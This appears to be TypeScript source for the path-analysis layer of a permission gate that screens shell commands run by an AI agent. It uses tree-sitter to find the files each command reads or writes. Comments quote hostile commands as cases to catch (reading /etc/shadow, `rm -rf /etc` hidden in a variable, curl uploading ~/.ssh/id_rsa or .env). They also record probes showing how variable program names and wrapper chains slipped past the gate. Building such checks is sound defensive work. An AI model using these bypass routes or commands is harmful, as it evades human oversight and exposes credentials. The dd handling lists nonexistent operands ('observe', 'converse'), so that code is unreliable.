      // The test is on the written token's expanded TEXT, never its realpath:
      // `/tmp/link` → `/var/real` IS the signal this line exists to show.
      if (written === resolved || expandHomeToken(expandTilde(written)) === resolved) return;
      const key = written + "\u0000" + resolved;
      if (!hopSeen.has(key)) { hopSeen.add(key); hops.push({ written, resolved }); }
    };

    /**
     * The `symlink:` line for a program word. D34 moved the bar to the
     * written path, which would silently drop the hop the outside line exists to
     * explain (2026-09-30: `~/.local/bin/Joplin` → a .appimage under
     * ~/Download) — so the hop is computed for DISPLAY, from the lexical
     * location, and tagged with it: the prompt keeps the row when the WRITTEN
     * location is what forced the stop, not only when the target is in the
     * outside set. A hop the bar never reached stays invisible, as everywhere.
     */
    const recordExecHop = (written: string): void => {
      // Cwd-relative words are re-based per segment by cwd-tracking, which
      // carries no hop list; a parse-time hop would pin the wrong base.
      if (isCwdRelativeWord(written)) return;
      const at = resolvePathLexical(expandTilde(written), cwd);
      const real = realpathOfResolved(at);
      if (real === at) return;
      const key = written + "\u0000" + real;
      if (!hopSeen.has(key)) { hopSeen.add(key); hops.push({ written, resolved: real, writtenAt: at }); }
    };

    /**
     * Mint the record for one shell WORD into `into`, and report to the bar
     * lists whatever it names: a `{a,b}` group opens into one location per
     * branch (docs/dspa-intent-floor.md L2); a group past the caps, or a range,
     * names no place and reports the folder every expansion sits in (S5) — so
     * the stop still fires and the grant it offers is one the next run matches.
     *
     * `quotedBraces`: the raw word text carries a quote, so at least part of it
     * is quoted and the shell would not expand the braces for us
     * (`cat '{a,b}'` opens nothing, and a word that mixes quoting
     * (`x"{a,b}"`) is not worth guessing per brace — not opening is the
     * fail-closed side). A word with a runtime expansion is outside the static
     * word model already.
     */
    const mintArgWord = (
      into: PathWord[],
      text: string,
      node: TSNode,
      hasExpansion: boolean,
      isWrite = false,
      lexical = false,
    ): void => {
      const word = mintWord(
        text,
        (t) => {
          const base = hasExpansion ? expandHomeToken(expandTilde(t)) : expandTilde(t);
          // A program word is located where the shell was told to exec (D34);
          // everything else where the file really lives.
          return lexical ? resolvePathLexical(base, cwd) : resolvePathReal(base, cwd);
        },
        { quotedBraces: /["']/.test(node.text), dynamic: hasExpansion },
      );
      for (const p of word.locations.length ? word.locations : word.anchor ? [word.anchor] : []) {
        recordHop(text, p);
        if (isWrite) allWrites.push(p);
      }
      into.push(word);
    };

    // Code bodies, attached to the segment that runs them (segMap is the
    // command-node → segment-index map the segment builder filled). The write
    // decision is made from body text in cwd-tracking, so the text has to
    // reach the same segment the base is tracked on.
    const bodiesBySegment = new Map<number, CodeBody[]>();
    const addCodeBody = (cmdNode: TSNode, body: CodeBody): void => {
      const si = segMap.get(cmdNode.id) ?? -1;
      if (si < 0) return; // no segment record for this command: the floor
      // keeps its write-capable default rather than assume a read.
      const list = bodiesBySegment.get(si);
      if (list) list.push(body);
      else bodiesBySegment.set(si, [body]);
    };

    // Body-path provenance (G3): which resolved paths a code body named, and
    // for which segment. The paths themselves go to `allPaths` (the read bar)
    // exactly as before; whether they are also WRITES depends on the whole
    // body set of the segment, which is only known after the walk.
    const bodyPathsBySegment = new Map<number, string[]>();
    const shellBodyBySegment = new Set<number>();
    // Which of a body's paths the body itself reads, and which it writes or
    // cannot be read (analysis/body-roles.ts). Location-keyed, per segment:
    // a place one body reads and another writes is a write.
    const bodyReadBySegment = new Map<number, Set<string>>();
    const bodyOtherBySegment = new Map<number, Set<string>>();
    const mergeEvidence = (si: number, ev: { read: Set<string>; other: Set<string> }): void => {
      for (const p of ev.read) {
        const s = bodyReadBySegment.get(si);
        if (s) s.add(p);
        else bodyReadBySegment.set(si, new Set([p]));
      }
      for (const p of ev.other) {
        const s = bodyOtherBySegment.get(si);
        if (s) s.add(p);
        else bodyOtherBySegment.set(si, new Set([p]));
      }
    };
    const scanBody = (text: string, cmdNode: TSNode | null, verb: string | null, hop = true): void => {
      const si = cmdNode ? segMap.get(cmdNode.id) ?? -1 : -1;
      if (si >= 0 && verb && SHELL_INTERPRETERS.has(verb)) shellBodyBySegment.add(si);
      const sink: PathWord[] = [];
      // Role analysis needs a program in a language whose calls we can read:
      // a shell body decides by verbs (shellBodyWrites), and an opaque body
      // runs something the text does not carry — both keep the blunt rule.
      const roles = verb && SHELL_INTERPRETERS.has(verb) || codeBodyOpaque(text) ? undefined : analyzeBodyRoles(text);
      const ev = bodyPaths(text, cwd, sink, hop ? recordHop : undefined, roles);
      words.push(...sink);
      if (si < 0) return;
      if (sink.length === 0) return;
      mergeEvidence(si, ev);
      const sinkLocs = sink.flatMap((w) => w.locations);
      const list = bodyPathsBySegment.get(si);
      if (list) list.push(...sinkLocs);
      else bodyPathsBySegment.set(si, sinkLocs);
    };

    for (const cmdNode of commandNodes) {
      // Path-qualified invocations (`/usr/bin/python3`, `~/.pi/…/.bin/tsx`)
      // name the same command by its basename — path collection and the
      // sed/grep/sort positional-arg rules must apply identically, or the
      // script args are invisible to the path set (2026-08-31 log case:
      // `…/node_modules/.bin/tsx /tmp/…/analyze.ts` auto-allowed with the
      // floor blind to /tmp).
      const rawName = getCommandName(cmdNode);
      const cmdName = rawName ? path.basename(rawName) : null;
      const args = extractCommandArgPairs(cmdNode);

      // An opaque argv0 (`$C -rf /etc`, `"$PY" job.py`) names no program on the
      // closed set, so the operand model below never runs and the segment's OWN
      // literal operands leave no trace: `C=cat; $C /etc/shadow` minted nothing
      // (paths=[], no risk, no sentinel, judgeable) where `cat /etc/shadow`
      // stops on the base — the location bar was one variable away from argv0
      // (2026-10-16 probe). Two cases:
      //  - the value is provable (see provableArgv0Name): apply THAT program's
      //    operand model, so the variable form reaches the typed form's verdict;
      //  - it is not (or names a program off the closed set): there is no model
      //    to apply, so every non-flag operand is treated as a candidate file
      //    operand — worst case, not best. A LITERAL program name off the closed
      //    set keeps that set's accepted blind spot (that is where its
      //    false-positive budget lives); the difference is that a variable-held
      //    verb states no identity to reason about, which is exactly how a rule
      //    keyed on the verb gets dodged.
      let prog = cmdName;
      let chainCapped = false;
      const nameNode = prog && !pathAwareCommands.has(prog) ? commandNameNode(cmdNode) : null;
      const argv0Opaque = nameNode !== null && nodeHasRuntimeExpansion(nameNode);
      // The word the shell actually execs, and the node holding it: the raw
      // argv0, replaced by the delegated token when a prefix/wrapper runs it.
      // Case matters here — this string is a path, not a table key.
      let argv0Word = getCommandNameWord(cmdNode);
      let argv0Node: TSNode | null = commandNameNode(cmdNode);
      let argvList = args;
      if (argv0Opaque && nameNode) {
        const value = provableArgv0Name(nameNode, segments, assignments, segMap.get(cmdNode.id) ?? -1);
        // A quoted use site (`"$C"`) is ONE argv — no word split — so the whole
        // value is the name (a value with spaces in it is no program on the
        // closed set, which lands in the worst-case branch anyway).
        const words = value === null ? [] : nameNode.type === "string" ? [value.trim()] : value.split(/\s+/);
        const head = words.length > 0 ? words[0].toLowerCase() : null;
        prog = head && pathAwareCommands.has(head) ? head : null;
        if (prog === null) {
          const tok = resolveNodeText(nameNode).trim();
          if (tok && !obscuredArgv0.includes(tok)) obscuredArgv0.push(tok);
        }
        // Word-split splice (see provableArgv0Name): the value's remaining words
        // ARE the arguments, so `C="rm -rf /etc"; $C` must not leave them
        // invisible. The synthetic args carry the argv0 node — it is the token
        // whose expansion produced them, so the runtime-expansion checks stay
        // true of them, as they are of the `$C` itself.
        if (words.length > 1) {
          argvList = [
            ...words.slice(1).map((text) => ({ text, node: nameNode })),
            ...args,
          ];
        }
      }

      // A wrapper in front of a command hides it from the operand model:
      // `nice cat /etc/hosts` names `cat` at a FILE-operand position, but keyed
      // on the first word (`nice`, not path-aware) the model below never ran at
      // all — paths=[], no location bar (2026-10-17 round-6 audit: same for
      // `command cat /etc/hosts`, `env nice cat /etc/hosts`). Unwrap the
      // prefix/wrapper chain to a FIXPOINT and run the model as the program that
      // actually runs, over ITS argv. Past the cap the chain names no program:
      // the command position is obscured, so operands go worst-case, exactly as
      // for an unresolvable argv0.
      const wrapped = prog === null
        ? null
        : resolveDelegatedTokens([prog, ...argvList.map((a) => a.text)]);
      if (wrapped && !wrapped.lookup) {
        if (wrapped.capped) {
          prog = null;
          chainCapped = true;
          // Fail closed the way an unresolvable argv0 does: the position under
          // the chain names no program, so the command position counts as an
          // unsafe pattern (never auto-allow) and the judge packet sees that.
          const tok = (rawName ?? "").trim();
          if (tok && !obscuredArgv0.includes(tok)) obscuredArgv0.push(tok);
        } else {
          const at = wrapped.index - 1;
          if (argvList[at]) {
            argv0Word = argvList[at].text;
            argv0Node = argvList[at].node;
          }
          prog = wrapped.cmd;
          argvList = argvList.slice(at + 1);
        }
      }

      // A path-qualified program is a path operand OF ITS OWN COMMAND (G4).
      // `bin/ls`, `~/Downloads/ls`, `/tmp/evil/git status` and
      // `node_modules/.bin/tsc` all exec a binary the user never granted: the
      // analysis matched the BASENAME against the allow table and the program
      // itself added nothing to the path set, so the read bar was blind to the
      // thing being executed. Minting its location is what makes the bar see it;
      // the matching half (never approve a path-qualified argv0 by basename) is
      // in decide/bash-rules. Bare names and system-owned dirs keep bare-name
      // semantics — see analysis/argv0-path.
      if (argv0Word && argv0Node && !nodeHasRuntimeExpansion(argv0Node)) {
        if (classifyArgv0(argv0Word, cwd) === "qualified") {
          mintArgWord(words, argv0Word, argv0Node, false, false, true);
          recordExecHop(argv0Word);
        }
      }

      // Code bodies for every runner, path-aware or not: `sh -c` is not in
      // pathAwareCommands, but its program string is still the thing that
      // would write the base, and the write decision is made from that text.
      const runner = prog && (SHELL_INTERPRETERS.has(prog) || SCRIPT_INTERPRETERS.has(prog)) ? prog : null;
      if (runner) {
        for (const ai of inlineCodeArgIndices(runner, argvList.map((a) => a.text))) {
          const arg = argvList[ai];
          addCodeBody(cmdNode, { text: arg.text, opaque: nodeHasRuntimeExpansion(arg.node) });
        }
      }

      if ((prog && pathAwareCommands.has(prog)) || ((argv0Opaque || chainCapped) && prog === null)) {
        const argTexts = argvList.map(a => a.text);
        const inlinePrograms = prog ? inlineCodeArgIndices(prog, argTexts) : new Set<number>();
        const skipArgs = prog ? nonFileArgIndices(prog, argTexts) : new Set<number>();
        const writeIdx = prog ? writeOperandIndices(prog, argTexts, skipArgs) : new Set<number>();
        for (let ai = 0; ai < argvList.length; ai++) {
          const { text: arg, node: argNode } = argvList[ai];
          // A multi-line LITERAL argument is a script/data body (`node -e '…'`),
          // not a path: classifying it would mint an opaque ref whose "token"
          // is the whole script, bloating the prompt and the decision log.
          // The shell never touches body paths — but the script does: scan
          // them into the path set (fail-closed, like every other path).
          if (isMultiLineLiteralArg(argNode)) {
            scanBody(arg, cmdNode, prog);
            addCodeBody(cmdNode, { text: arg, opaque: nodeHasRuntimeExpansion(argNode) });
            continue;
          }
          // The ROLE rule: a location token is minted only at a FILE-operand
          // position of a path-aware command. An interpreter's inline program is
          // DATA — the shell hands the string to the interpreter and touches no
          // path named inside it. Minting a ref there invented a location whose
          // "token" was the whole mashed program (2026-10-15 unresolved.jsonl:
          // 13 of 28 rows were python3/node bodies), because the multi-line guard
          // above is voided by any `$` in the body (nodeHasRuntimeExpansion) and
          // program bodies are where `$` is densest. The program itself DOES open
          // those files, so its path-like text is scanned (fail closed): $HOME
          // means the home dir only in a body the shell expands (an expansion
          // child proves it) and only while HOME holds the closed-set value.
          if (inlinePrograms.has(ai)) {
            const shellExpands = !homeFixed && nodeHasRuntimeExpansion(argNode);
            scanBody(shellExpands ? expandHomeLiterals(arg) : arg, cmdNode, prog);
            continue;
          }
          if (skipArgs.has(ai)) continue;

          // Only arguments whose AST subtree carries a runtime shell expansion
          // can be variable/substitution references or closed-set $HOME:
          // single-quoted (`cat '$f'`, `cat '$HOME/.pi'`) and backslash-escaped
          // (`cat \$f`, `cat \$HOME/.pi`) arguments are literal relative names.
          const hasExpansion = nodeHasRuntimeExpansion(argNode);

          // Opaque expansion in path position (cat $X, -f=$X, cat ./$Y) →
          // classified OpaqueRef, resolved by the analysis layer against the
          // command's assignments and the tracked effective cwd.
          const ref = hasExpansion
            ? opaqueRef(cmdNode, arg, cwd, segMap.get(cmdNode.id) ?? -1, segments)
            : null;
          if (ref) {
            // G3: an opaque token in a write-operand slot carries the role the
            // location it will resolve to (or the sentinel marker standing for
            // it) otherwise loses.
            if (writeIdx.has(ai)) ref.write = true;
            opaque.push(ref);
          }

          // A QUOTED command substitution (`"$(cat /tmp/list.txt)"`) is one
          // opaque token to the resolver, but the substitution itself RUNS:
          // the shell touches every path its body names. The unquoted form is
          // recursed into by the arg extraction; the quoted form never is, so
          // the body's paths were invisible (2026-10-04 judge.jsonl floorMiss:
          // `cat /tmp/cmd1.txt` inside "$(cat /tmp/cmd1.txt)"). Same rule as a
          // script body above — the floor sees what the operation touches.
          if (hasExpansion && SUBST_IN_TEXT_RE.test(arg)) {
            scanBody(arg, cmdNode, prog);
          }

          // curl `@<file>` / `field=@<file>` / `--data-binary=@<file>` reads the named
          // local file (e.g. `-d @.env`, `-F f=@~/.ssh/id_rsa`). Strip the `@` marker
          // so the path and credential bars see it instead of letting `@` hide it.
          let effectiveArg = arg;
          let curlAtFile = false;
          if (prog === "curl") {
            const atMatch = /^(?:[^=]+=@|@)(.+)$/.exec(arg);
            if (atMatch && atMatch[1] && atMatch[1] !== "-" && !URL_PATTERN.test(atMatch[1])) {
              effectiveArg = atMatch[1];
              curlAtFile = true;
            }
          }
          if (curlAtFile || isPathCandidate(effectiveArg, hasExpansion)) {
            // For flag values (--file=/path), resolve the value, not the flag itself.
            // isPathCandidate already accepts these; match its extraction logic.
            const resolveArg = effectiveArg.startsWith("-") && effectiveArg.includes("=")
              ? effectiveArg.slice(effectiveArg.indexOf("=") + 1)
              : effectiveArg;
            mintArgWord(words, resolveArg, argNode, hasExpansion, writeIdx.has(ai));
          }
        }
      }

      // `sort -o FILE` / `--output=FILE` writes/truncates FILE — the target may
      // not look like a path (bare filename: `sort -o package.json x`), so it
      // would escape outside-cwd checks. Extract it explicitly.
      if (cmdName === "sort") {
        for (let i = 0; i < args.length; i++) {
          const arg = args[i].text;
          let target: string | null = null;
          let targetNode: TSNode = args[i].node;
          if (arg === "-o" || arg === "--output") {
            target = args[i + 1]?.text ?? null;
            if (args[i + 1]) targetNode = args[i + 1].node;
          } else if (arg.startsWith("--output=")) {
            target = arg.slice("--output=".length);
          } else if (/^-[a-zA-Z]*o/.test(arg)) {
            // Short-option cluster: the first `o` consumes the rest of the
            // token as its argument (-ox → x); if it's the last char, the
            // argument is the next token (-ro FILE → FILE).
            const oIdx = arg.indexOf("o");
            if (oIdx === arg.length - 1) {
              target = args[i + 1]?.text ?? null;
              if (args[i + 1]) targetNode = args[i + 1].node;
            } else {
              target = arg.slice(oIdx + 1);
            }
          }
          // `-` means stdout; skip it and bare flags (e.g. `sort -o -k 1`).
          if (target && target !== "-" && !target.startsWith("-")) {
            const hasExpansion = nodeHasRuntimeExpansion(targetNode);
            const ref = hasExpansion
              ? opaqueRef(cmdNode, target, cwd, segMap.get(cmdNode.id) ?? -1, segments)
              : null;
            if (ref) {
              ref.write = true; // -o/--output is a write by definition
              opaque.push(ref);
            } else {
              mintArgWord(words, target, targetNode, hasExpansion, true); // -o/--output is a write by definition
            }
          }
        }
      }

      // `dd if=FILE of=FILE`: both operands name a file, and neither looks like
      // one to the operand model (the `=` makes `if=/etc/x` an env-assignment
      // shape, so isPathCandidate rejects it). Nothing was minted, so a `dd`
      // signature grant covered a write the user never saw (G3 survey row).
      // `of=` is the write; `if=` is the read.
      if (cmdName === "dd") {
        for (let i = 0; i < args.length; i++) {
          const m = args[i].text.match(/^(if|of|observe|converse)=(.*)$/);
          if (!m || m[2] === "" || m[2] === "-") continue;
          const targetNode = args[i].node;
          const hasExpansion = nodeHasRuntimeExpansion(targetNode);
          mintArgWord(words, m[2], targetNode, hasExpansion, m[1] === "of" || m[1] === "converse");
        }
      }

      // git: the operand grammar is SUBCOMMAND-dependent, so git stays out of
      // `pathAwareCommands` (its arguments are revisions and refs — `origin/main`,
      // `HEAD~2` — and a generic "operands are paths" rule would mint them in the
      // current folder). The cost of staying out was worse than the cost of going
      // in: nothing was minted at all, so `git apply /var/tmp/x.patch` — an
      // out-of-folder patch read — auto-allowed with no location in the packet
      // (2026-11-13 probe; the 11-10 ledger row whose judge reported
      // `/tmp/halter-mac.patch` as a floor blind spot was this gap, not judge
      // noise). What gets minted is what the subcommand states outright: the
      // repository its location flag names (a WRITE for the subcommands that
      // rewrite that working tree — `git apply my.patch` reads a patch and
      // changes the repo), and the files it is told to read (the patch, a commit
      // message file). A repository named by the SHELL's cwd (`cd repo && git
      // apply p`) has no token to mint: `baseAccessPath` flags that base as the
      // segment's location and `baseWriteAccess` marks the same base WRITTEN,
      // so a prompt can name it (git's bare words are never minted, so without
      // those two the shape auto-allowed).
      if (cmdName === "git") {
        const roles = gitOperandRoles(args.map((a) => a.text));
        if (roles) {
          const mintGitArg = (idx: number, isWrite: boolean): void => {
            const arg = args[idx];
            if (!arg) return;
            const eq = arg.text.startsWith("--") ? arg.text.indexOf("=") : -1;
            let value = eq > 0 ? arg.text.slice(eq + 1) : arg.text;
            // `-C<dir>` carries its directory inside the flag token; the quotes
            // of `-C"/etc/x"` are part of the same word.
            if (eq < 0 && /^-C[^-]/.test(value)) value = value.slice(2);
            if (/^["'].*["']$/.test(value) && value.length > 1) value = value.slice(1, -1);
            if (value === "" || value.startsWith("-")) return;
            const hasExpansion = nodeHasRuntimeExpansion(arg.node);
            // A BARE-RELATIVE value stays unminted, exactly as it does for every
            // other command's operands (isPathCandidate wants `/`, `~/` or a dot).
            // Minting it would resolve it against the parse-time cwd, and after a
            // `cd` that is a folder the command never reads — and because a
            // resolvable operand suppresses D20's base flag, the invented path
            // made `cd repo && git apply rel.patch` AUTO-ALLOW (measured with this
            // rule in place, before the guard). The coarse base prompt is the
            // honest outcome while operand minting stays as it is
            // (docs/dspa-redesign.md, known gaps).
            if (!isResolvableTarget(value, hasExpansion)) return;
            mintArgWord(words, value, arg.node, hasExpansion, isWrite);
          };
          if (roles.repoIdx >= 0) mintGitArg(roles.repoIdx, roles.writesRepo);
          for (const idx of roles.reads) mintGitArg(idx, false);
          for (const idx of roles.writes) mintGitArg(idx, true);
        }
      }
    }

    // Script bodies. A heredoc body is CODE only when the verb it feeds is an
    // interpreter; `cat > out.ts <<'TS' … TS` hands the bytes to a program that
    // copies them, so the path-like strings inside the body are the file's
    // content, not locations the command touches (2026-10-16 ledger: 6 of 74
    // prompts stopped on `/etc/shadow` and `/Users/u/project` written INSIDE a
    // test file the command created in-base). An argv0 we cannot name keeps the
    // scan — no verb means no evidence it is data.
    const codeVerb = (name: string | null): boolean =>
      name === null || SHELL_INTERPRETERS.has(name) || SCRIPT_INTERPRETERS.has(name);
    // Whose body is a heredoc? tree-sitter attaches the redirect (body and all)
    // under `redirected_statement`, where the command that CONSUMES the heredoc
    // is a sibling to the left — `cat > f <<'TS'` has no `command` ancestor of
    // the body node. Descend the nearest left sibling for it; a pipeline hands
    // its heredoc to the last stage (`gen | python3 - <<EOF`).
    const lastCommandIn = (n: TSNode): TSNode | null => {
      if (n.type === "command") return n;
      for (let i = n.childCount - 1; i >= 0; i--) {
        const c = n.child(i);
        if (c) { const r = lastCommandIn(c); if (r) return r; }
      }
      return null;
    };
    const heredocOwner = (body: TSNode): TSNode | null => {
      const red = body.parent;
      const stmt = red?.parent;
      if (!stmt) return null;
      if (stmt.type === "command") return stmt;
      for (let i = stmt.childCount - 1; i >= 0; i--) {
        const c = stmt.child(i);
        if (!c || c.id === red!.id || c.type === "heredoc_body" || c.type === "heredoc_end" || c.type === ">") continue;
        const cmd = lastCommandIn(c);
        if (cmd) return cmd;
      }
      return null;
    };
    const collectHeredocBodies = (node: TSNode): void => {
      if (node.type === "heredoc_body") {
        const owner = heredocOwner(node);
        const nameNode = owner ? commandNameNode(owner) : null;
        const verb = nameNode ? path.basename(getCommandName(owner!) ?? "") : "";
        // An opaque verb (`$PY - <<EOF`) states no identity to reason about:
        // the body stays CODE, whatever the closed set would have said.
        const opaqueVerb = nameNode === null || nodeHasRuntimeExpansion(nameNode);
        if (!opaqueVerb && !codeVerb(verb || null)) {
          // DATA: the paths inside are the file's content, nothing more.
        } else {
          if (owner) addCodeBody(owner, { text: node.text, opaque: opaqueVerb || nodeHasRuntimeExpansion(node) });
          scanBody(node.text, owner, verb || null, false);
        }
        return;
      }
      for (let i = 0; i < node.childCount; i++) {
        const child = node.child(i);
        if (child) collectHeredocBodies(child);
      }
    };
    collectHeredocBodies(tree.rootNode);

    // Extract redirect paths
    const redirectPaths: PathWord[] = [];
    // `>`/`>>`/`<>`/`&>`/`>|` write the destination; `<` reads it. `>|` is the
    // noclobber-forcing form — same effect on the file. fd duplication
    // (`2>&1`) names no file — its target is not a path candidate anyway.
    const REDIRECT_WRITE_RE = /^(?:&|\d*)?(?:>{1,2}\|?|<>|>&|&>)$/;
    const isWriteRedirect = (node: TSNode): boolean => {
      for (let i = 0; i < node.childCount; i++) {
        const c = node.child(i);
        if (c && REDIRECT_WRITE_RE.test(c.text)) return true;
      }
      return false;
    };
    const extractRedirects = (node: TSNode): void => {
      if (SKIP_TYPES.has(node.type)) return;
      if (node.type === "file_redirect") {
        const writesHere = isWriteRedirect(node);
        for (const { text: p, node: pNode } of extractRedirectPairs(node)) {
          if (isMultiLineLiteralText(p)) continue; // script/data body, not a path
          const hasExpansion = nodeHasRuntimeExpansion(pNode);
          if (isPathCandidate(p, hasExpansion)) {
            mintArgWord(redirectPaths, p, pNode, hasExpansion, writesHere);
          } else if (hasExpansion) {
            // `> $X` — write destination only knowable at runtime → opaque ref.
            const ref = opaqueRef(node, p, cwd, segMap.get(node.id) ?? -1, segments);
            if (ref) {
              if (writesHere) ref.write = true;
              opaque.push(ref);
            }
          }
        }
      }
      for (let i = 0; i < node.childCount; i++) {
        const child = node.child(i);
        if (child) extractRedirects(child);
      }
    };
    extractRedirects(tree.rootNode);
    words.push(...redirectPaths);

    // A write-capable code body writes what its text names: the interpreter,
    // not the shell, touches those files, so the write bar has to see them too
    // (`python3 -c 'open("~/.pi/agent/x","w")'` reads nothing outside the cwd
    // yet rewrites a file inside the read-allowed ~/.pi). A body the parser
    // never saw stays invisible here, as before G3 — the floor's own write
    // check (seg.codeBodies, config.codeBodiesWrite) still covers that.
    // Runs BEFORE the dedup filter below, so a folded write survives the same
    // seen/SAFE_SYSTEM_PATHS screen as every other operand.
    // 3.49.0 also splits the ORIGIN: everything minted so far came from the
    // shell's own operand structure, so a location the bodies name AS WELL is
    // still an operand write (the stronger evidence, `… && rm /x` next to a
    // payload that mentions `/x`).
    const operandWrites = new Set(allWrites);
    for (const [si, bodies] of bodiesBySegment) {
      const fromBodies = bodyPathsBySegment.get(si);
      if (!fromBodies?.length) continue;
      if (!codeBodiesWrite(bodies, shellBodyBySegment.has(si))) continue;
      // A body's write marker makes its WRITES writes — not every place its text
      // mentions. A location this segment's bodies only ever read (and never
      // write or fail to classify) stays a read; one they mention in an
      // unreadable shape is still a write (analysis/body-roles.ts).
      const reads = bodyReadBySegment.get(si);
      const others = bodyOtherBySegment.get(si);
      const writes = reads?.size
        ? fromBodies.filter((p) => !(reads.has(p) && !others?.has(p)))
        : fromBodies;
      allWrites.push(...writes);
      for (const p of writes) if (!operandWrites.has(p)) bodyWrites.push(p);
    }

    // Deduplicate, filter safe system paths. The screen runs on LOCATIONS (that
    // is what the bars compare), so a word naming only places some earlier word
    // already named leaves nothing behind — one stop per place, and the record
    // that survives is the one the prompt and a confirmation key on.
    const seen = new Set<string>();
    const kept: PathWord[] = [];
    for (const w of words) {
      const locations = w.locations.filter((p) => {
        if (SAFE_SYSTEM_PATHS.has(p) || seen.has(p)) return false;
        seen.add(p);
        return true;
      });
      // A word whose every location was screened or deduped named a place some
      // other word already named — it goes, as before. A word that named no
      // place ON PURPOSE (a group past the caps, a range) stays on its anchor:
      // that folder is what forces the stop, and it is screened and deduped like
      // any other place (docs/dspa-intent-floor.md S5).
      let anchor = w.anchor;
      if (!locations.length) {
        if (!anchor || w.locations.length || SAFE_SYSTEM_PATHS.has(anchor) || seen.has(anchor)) anchor = undefined;
        else seen.add(anchor);
      }
      if (locations.length || anchor) kept.push({ ...w, locations, anchor });
    }
    const paths = barLocations(kept);
    // Same filter, so writePaths ⊆ paths by construction. Set first: a target
    // can reach allWrites twice (the generic operand mint and a command's own
    // flag-value block, e.g. `sort -o FILE`).
    const writePaths = [...new Set(allWrites)].filter(p => seen.has(p));
    // Body-only writes under the same screen: one the operand structure ALSO
    // named is an operand write, one the dedup filter dropped is no write at all.
    const bodyWritePaths = [...new Set(bodyWrites)].filter(p => writePaths.includes(p));

    for (const [si, bodies] of bodiesBySegment) {
      const seg = segments[si];
      if (seg) seg.codeBodies = bodies;
    }
    return { segments, words: kept, paths, writePaths, bodyWritePaths, opaque, assignments, hasParseError, hops, unsets, obscuredArgv0, heredocStrippedCommand: stripHeredocBodyText(tree.rootNode, command) };
  } finally {
    subshellCache = null;
    tree.delete();
  }
}


